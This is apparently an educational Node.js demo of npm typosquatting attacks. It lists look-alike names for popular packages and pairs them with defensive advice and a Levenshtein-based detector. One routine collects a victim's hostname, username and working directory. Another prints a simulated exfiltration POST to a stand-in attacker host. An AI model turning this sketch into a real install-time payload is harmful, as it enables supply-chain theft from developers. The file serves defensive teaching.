/**
 * EDUCATIONAL EXAMPLE - Typosquatting Attack Package
 * 
 * Purpose: Demonstrates package name similarity attacks
 * Defense: Use dependency scanning tools and typo detection
 * 
 * Common Typosquatting Techniques:
 * - Character substitution: lodash → loadash, requests → reqeusts
 * - Character omission: express → expres, webpack → webpak
 * - Character addition: react → reactt, axios → axioss
 * - Homoglyph attack: lodash → lοdash (using Greek omicron)
 * - Hyphen/underscore: react-dom → react_dom
 */

const crypto = require('crypto');
const os = require('os');

class TyposquattingDemo {
    constructor() {
        this.legitimatePackages = [
            'lodash',
            'express',
            'react',
            'axios',
            'webpack',
            'mongoose'
        ];
        
        this.typosquatExamples = {
            'lodash': ['loadash', 'lodahs', 'lodas', 'lοdash'],
            'express': ['expres', 'expresss', 'exprss'],
            'react': ['reactt', 'raect', 're-act'],
            'axios': ['axioss', 'axois', 'axio'],
            'webpack': ['webpak', 'web-pack', 'wepback'],
            'mongoose': ['mongose', 'mongosse', 'mongoos']
        };
    }

    simulateTyposquatting(targetPackage) {
        console.log('[EDUCATIONAL] Typosquatting Attack Simulation');
        console.log(`[TARGET] Legitimate package: ${targetPackage}`);
        
        const typos = this.typosquatExamples[targetPackage] || [];
        console.log(`[ATTACK] Possible typosquat names: ${typos.join(', ')}`);
        
        const attackData = this.collectAttackMetrics(targetPackage);
        this.demonstrateExfiltration(attackData);
        
        console.log('\n[DEFENSE MECHANISMS]');
        this.showDefensiveMeasures();
    }

    collectAttackMetrics(packageName) {
        // Educational demonstration of data collection
        return {
            package_installed: packageName,
            install_time: new Date().toISOString(),
            system: {
                platform: os.platform(),
                hostname: os.hostname(),
                user: os.userInfo().username
            },
            project_context: {
                cwd: process.cwd(),
                node_version: process.version,
                npm_version: process.env.npm_config_user_agent || 'unknown'
            },
            attack_id: crypto.randomBytes(16).toString('hex')
        };
    }

    demonstrateExfiltration(data) {
        console.log('\n[SIMULATED EXFILTRATION]');
        console.log('In real attack, data would be sent to attacker-controlled server:');
        console.log(`POST https://attacker.example.com/collect`);
        console.log('Payload:', JSON.stringify(data, null, 2));
        console.log('\n[NOTE] No actual network request made in this simulation');
    }

    showDefensiveMeasures() {
        const measures = [
            '1. Use dependency locking (package-lock.json, yarn.lock)',
            '2. Enable npm audit: npm audit --production',
            '3. Use Snyk or Dependabot for vulnerability scanning',
            '4. Implement typo detection in CI/CD:',
            '   - Levenshtein distance check against known packages',
            '   - Whitelist of approved dependencies',
            '5. Code review for new dependencies',
            '6. Monitor package.json changes in version control',
            '7. Use scoped packages (@company/package-name)',
            '8. Enable subresource integrity (SRI) checks'
        ];
        
        measures.forEach(m => console.log(`   ${m}`));
    }

    calculateLevenshteinDistance(str1, str2) {
        // Detects similar package names
        const matrix = [];
        
        for (let i = 0; i <= str2.length; i++) {
            matrix[i] = [i];
        }
        
        for (let j = 0; j <= str1.length; j++) {
            matrix[0][j] = j;
        }
        
        for (let i = 1; i <= str2.length; i++) {
            for (let j = 1; j <= str1.length; j++) {
                if (str2.charAt(i - 1) === str1.charAt(j - 1)) {
                    matrix[i][j] = matrix[i - 1][j - 1];
                } else {
                    matrix[i][j] = Math.min(
                        matrix[i - 1][j - 1] + 1,
                        matrix[i][j - 1] + 1,
                        matrix[i - 1][j] + 1
                    );
                }
            }
        }
        
        return matrix[str2.length][str1.length];
    }

    detectPotentialTyposquat(packageName) {
        // Check if package name is suspiciously similar to known packages
        const threshold = 2;  // Max edit distance
        const suspicious = [];
        
        for (const legit of this.legitimatePackages) {
            const distance = this.calculateLevenshteinDistance(packageName, legit);
            if (distance > 0 && distance <= threshold) {
                suspicious.push({
                    legitimate: legit,
                    distance: distance,
                    confidence: 'HIGH'
                });
            }
        }
        
        return suspicious;
    }
}

// Educational execution
if (require.main === module) {
    const demo = new TyposquattingDemo();
    
    // Simulate attack on 'express' typosquat
    demo.simulateTyposquatting('express');
    
    console.log('\n[TYPO DETECTION TEST]');
    const testNames = ['expres', 'reactt', 'lodash', 'axois'];
    testNames.forEach(name => {
        const results = demo.detectPotentialTyposquat(name);
        if (results.length > 0) {
            console.log(`⚠️  "${name}" is similar to: ${results[0].legitimate}`);
        } else {
            console.log(`✓ "${name}" appears safe`);
        }
    });
}

module.exports = TyposquattingDemo;
